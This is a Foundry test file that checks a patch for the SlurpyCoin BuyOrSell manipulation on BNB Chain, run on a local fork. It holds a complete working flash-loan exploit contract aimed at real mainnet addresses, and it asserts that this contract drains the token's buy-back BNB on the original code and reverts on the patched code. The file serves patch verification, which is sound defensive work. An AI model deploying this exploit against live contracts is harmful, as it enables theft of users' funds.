// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the SlurpyCoin (Dec 2024) BuyOrSell manipulation.
//
// The fix (patch/fix.diff): _transfer decides whether to run BuyOrSell from a new
// counter, _feeTokensToSwap, that only _takeLiquidity raises (the 2% liquidity fee)
// and BuyOrSell's sell branch spends, instead of from balanceOf(address(this)), which
// anyone can top up with a plain transfer(). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/SlurpyCoin.sol) compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-12-SlurpyCoin_exp --match-path test/SlurpyCoin_patch.sol -vv

address constant P_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;
address constant P_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
address constant P_SLURPY = 0x72c114A1A4abC65BE2Be3E356eEde296Dbb8ba4c;
address constant P_DODO = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
address constant P_PAIR = 0x76A5a2Ef4AE2DdEAD0c8D5b704808637B414113C;

interface IDodoFlash {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

/// The DeFiHackLabs attack from test/SlurpyCoin_exp.sol (testExploit + DPPFlashLoanCall),
/// moved into its own contract so it can run against both versions. Logic unchanged.
contract SlurpyAttacker {
    function run() external {
        IDodoFlash(P_DODO).flashLoan(40 ether, 0, address(this), hex"00");
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) public {
        IERC20 wbnb = IERC20(P_WBNB);
        IERC20 slurpy = IERC20(P_SLURPY);

        wbnb.approve(P_ROUTER, type(uint256).max);

        IPancakeRouter router = IPancakeRouter(payable(P_ROUTER));
        address[] memory path = new address[](2);
        path[0] = P_WBNB;
        path[1] = P_SLURPY;

        uint256 amountOut = 1_300_000 ether;
        uint256 swapAmountOut = amountOut;
        for (uint256 i = 0; i < 16; i++) {
            uint256[] memory amounts = router.getAmountsIn(swapAmountOut, path);
            router.swapTokensForExactTokens(swapAmountOut, amounts[0], path, address(this), block.timestamp);
            for (uint256 j = 0; j < 15; j++) {
                uint256 amount = 100_000 ether;
                uint256 slurpyBal = 0;
                uint256 bal = 0;
                if (!(i > 0 && j == 0)) {
                    slurpyBal = slurpy.balanceOf(P_SLURPY);
                    bal = slurpy.balanceOf(address(this));
                    if (bal < amount) {
                        swapAmountOut = amountOut - bal;
                        break;
                    }
                }
                slurpy.transfer(P_SLURPY, amount - slurpyBal);
                slurpy.transfer(address(this), 1 wei);
                if (i == 15 && j >= 6) {
                    break;
                }
            }
        }

        amountOut = 1_300_000 ether;
        address[] memory helpers = new address[](8);
        for (uint256 i = 0; i < helpers.length; i++) {
            uint256[] memory amounts = router.getAmountsIn(amountOut, path);
            SlurpyHelper h = new SlurpyHelper();
            helpers[i] = address(h);
            router.swapTokensForExactTokens(amountOut, amounts[0], path, address(h), block.timestamp);
        }

        wbnb.approve(P_ROUTER, 0);
        slurpy.approve(P_ROUTER, type(uint256).max);

        address[] memory path2 = new address[](2);
        path2[0] = P_SLURPY;
        path2[1] = P_WBNB;
        for (uint256 i = 0; i < helpers.length; i++) {
            uint256 bal = slurpy.balanceOf(address(this));
            router.swapExactTokensForTokensSupportingFeeOnTransferTokens(bal, 0, path2, address(this), block.timestamp);
            uint256 helperBal = slurpy.balanceOf(helpers[i]);
            if (helperBal == 0) {
                break;
            }
            SlurpyHelper(helpers[i]).widthdraw(P_SLURPY);
        }
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            slurpy.balanceOf(address(this)), 0, path2, address(this), block.timestamp
        );

        slurpy.approve(P_ROUTER, 0);
        wbnb.transfer(P_DODO, baseAmount);
        wbnb.withdraw(wbnb.balanceOf(address(this)));
    }

    receive() external payable {}
}

contract SlurpyHelper {
    function widthdraw(address token) public {
        uint256 bal = IERC20(token).balanceOf(address(this));
        IERC20(token).transfer(msg.sender, bal);
    }
}

contract SlurpyCoinPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x72c114a1a4abc65be2be3e356eede296dbb8ba4c.hex";
    // SlurpyCoin storage: slot 15 packs counter (byte 0) and timeToSlurp (byte 1);
    // slot 19 is the patch's new _feeTokensToSwap (appended after presaleEnded, slot 18).
    bytes32 constant SLOT_COUNTER = bytes32(uint256(15));
    bytes32 constant SLOT_FEE_TOKENS = bytes32(uint256(19));
    uint256 constant NUM_TOKENS_TO_SELL = 100_000 ether;

    IERC20 constant SLURPY = IERC20(P_SLURPY);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 44_990_635 - 1);
        vm.label(P_SLURPY, "SlurpyCoin");
        vm.label(P_PAIR, "SLURPY/WBNB pair");
    }

    function _applyPatch() internal {
        vm.etch(P_SLURPY, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _counter() internal view returns (uint256) {
        return uint256(vm.load(P_SLURPY, SLOT_COUNTER)) & 0xff;
    }

    function _feeTokens() internal view returns (uint256) {
        return uint256(vm.load(P_SLURPY, SLOT_FEE_TOKENS));
    }

    function _pairWbnb() internal view returns (uint256) {
        return IERC20(P_WBNB).balanceOf(P_PAIR);
    }

    /// Control: on the original code the attack drains the token contract's BNB.
    function test_vulnerable_exploitDrainsBuybackBnb() public {
        uint256 tokenBnbBefore = P_SLURPY.balance;
        uint256 counterBefore = _counter();
        SlurpyAttacker attacker = _deployAttacker();
        attacker.run();
        emit log_named_uint("vulnerable: counter at fork block", counterBefore);
        emit log_named_decimal_uint("vulnerable: SlurpyCoin BNB before", tokenBnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: SlurpyCoin BNB after", P_SLURPY.balance, 18);
        emit log_named_decimal_uint("vulnerable: attacker profit (BNB)", address(attacker).balance, 18);
        assertGt(address(attacker).balance, 7 ether, "attacker profits");
        assertLt(P_SLURPY.balance, tokenBnbBefore, "token contract loses its buy-back BNB");
    }

    /// The patched contract: the same attack reverts and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 tokenBnbBefore = P_SLURPY.balance;
        uint256 pairWbnbBefore = _pairWbnb();
        uint256 counterBefore = _counter();
        SlurpyAttacker attacker = _deployAttacker();

        // The donated 100k SLURPY no longer fires BuyOrSell, so the contract keeps it and the
        // attacker's feed loop computes `amount - slurpyBal == 0` on its next round; the token
        // rejects a zero-amount transfer (`require(amount > 0)`, empty revert data).
        vm.expectRevert(bytes(""));
        attacker.run();

        emit log_named_decimal_uint("patched: SlurpyCoin BNB after", P_SLURPY.balance, 18);
        emit log_named_decimal_uint("patched: pair WBNB after", _pairWbnb(), 18);
        assertEq(address(attacker).balance, 0, "no profit");
        assertEq(P_SLURPY.balance, tokenBnbBefore, "buy-back BNB untouched");
        assertEq(_pairWbnb(), pairWbnbBefore, "pool untouched");
        assertEq(_counter(), counterBefore, "counter not wound");
    }

    /// The patched contract: donating SLURPY to the token contract (the attack's lever) no longer
    /// triggers a self-sell or advances the buy-back counter, however often it is repeated.
    function test_patched_donationsDoNotFireBuyOrSell() public {
        _applyPatch();
        address whale = makeAddr("whale");
        uint256 donation = NUM_TOKENS_TO_SELL;
        // Give the whale SLURPY from the pair's balance via a buy, then donate in a loop.
        _buy(whale, 0.8 ether);
        uint256 counterBefore = _counter();
        uint256 tokenBnbBefore = P_SLURPY.balance;
        uint256 feeBefore = _feeTokens();
        for (uint256 k = 0; k < 3 && SLURPY.balanceOf(whale) > donation; k++) {
            vm.startPrank(whale);
            SLURPY.transfer(P_SLURPY, donation);
            SLURPY.transfer(whale, 1); // the PoC's "trip the gate" transfer
            vm.stopPrank();
        }
        emit log_named_decimal_uint("patched: SlurpyCoin SLURPY balance", SLURPY.balanceOf(P_SLURPY), 18);
        emit log_named_decimal_uint("patched: fee tokens counted", _feeTokens(), 18);
        assertGe(SLURPY.balanceOf(P_SLURPY), NUM_TOKENS_TO_SELL, "contract holds >= numTokensToSell");
        assertEq(_feeTokens(), feeBefore, "donations are not fee income");
        assertEq(_counter(), counterBefore, "no self-sell fired");
        assertEq(P_SLURPY.balance, tokenBnbBefore, "contract BNB unchanged");
    }

    /// The patched contract still runs its tokenomics: once real liquidity-fee income reaches
    /// numTokensToSell, the next non-pair transfer sells it for BNB exactly as before.
    function test_patched_feeIncomeStillTriggersSelfSell() public {
        _applyPatch();
        // Honest buyers pay the 5% fee; 2% (the liquidity fee) is credited to the contract.
        for (uint256 k = 0; k < 20 && _feeTokens() < NUM_TOKENS_TO_SELL; k++) {
            _buy(makeAddr(string(abi.encodePacked("buyer", vm.toString(k)))), 0.7 ether);
        }
        uint256 feeBefore = _feeTokens();
        uint256 counterBefore = _counter();
        uint256 tokenBnbBefore = P_SLURPY.balance;
        emit log_named_decimal_uint("patched: fee tokens before trigger", feeBefore, 18);
        assertGe(feeBefore, NUM_TOKENS_TO_SELL, "enough fee income accrued");

        // Any non-pair transfer now runs BuyOrSell's sell branch.
        address alice = makeAddr("buyer0");
        vm.prank(alice);
        SLURPY.transfer(makeAddr("bob"), 1 ether);

        emit log_named_decimal_uint("patched: BNB earned by the self-sell", P_SLURPY.balance - tokenBnbBefore, 18);
        assertEq(_counter(), counterBefore + 1, "one self-sell");
        // 100k fee tokens sold; Alice's own transfer then pays the 2% liquidity fee as usual.
        assertEq(_feeTokens(), feeBefore - NUM_TOKENS_TO_SELL + (1 ether * 2) / 100, "fee tokens spent");
        assertGt(P_SLURPY.balance, tokenBnbBefore, "contract received BNB");
    }

    /// The fork state already holds code at the addresses the original test's CREATE chain
    /// (test contract -> attacker -> helpers) produces, so deploy the attacker with CREATE2.
    function _deployAttacker() internal returns (SlurpyAttacker) {
        return new SlurpyAttacker{salt: keccak256("slurpy-patch-test")}();
    }

    function _buy(address who, uint256 bnb) internal {
        vm.deal(who, bnb);
        address[] memory path = new address[](2);
        path[0] = P_WBNB;
        path[1] = P_SLURPY;
        vm.prank(who);
        IPancakeRouter(payable(P_ROUTER)).swapExactETHForTokensSupportingFeeOnTransferTokens{value: bnb}(
            0, path, who, block.timestamp
        );
    }
}
